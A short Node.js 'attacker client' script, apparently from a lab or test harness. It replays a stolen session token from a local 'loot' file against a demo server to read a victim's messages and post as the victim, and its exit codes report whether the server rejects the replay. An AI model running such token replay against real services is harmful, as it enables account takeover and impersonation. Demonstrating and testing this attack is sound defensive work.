// ATTACKER CLIENT — uses ONLY the stolen file: no password, no 2FA, no access to the
// victim's machine. Exit code 0 = attack worked, 1 = rejected.
const fs = require('node:fs');
const path = require('node:path');

const SERVER = process.env.SERVER ?? 'http://127.0.0.1:3000';

async function main() {
  const stolen = JSON.parse(fs.readFileSync(path.join(__dirname, 'loot', 'session.json'), 'utf8'));
  const headers = { authorization: `Bearer ${stolen.token}`, 'content-type': 'application/json' };

  const read = await fetch(`${SERVER}/messages`, { headers });
  if (!read.ok) {
    console.log(`[attacker] REJECTED: GET /messages -> HTTP ${read.status}`);
    process.exit(1);
  }
  console.log(`[attacker] read ${(await read.json()).length} messages as ${stolen.user}`);

  const post = await fetch(`${SERVER}/messages`, {
    method: 'POST',
    headers,
    body: JSON.stringify({ text: 'Hi! (sent from the attacker machine)' }),
  });
  if (!post.ok) {
    console.log(`[attacker] REJECTED: POST /messages -> HTTP ${post.status}`);
    process.exit(1);
  }
  console.log(`[attacker] posted a message as ${stolen.user}`);
}

main();
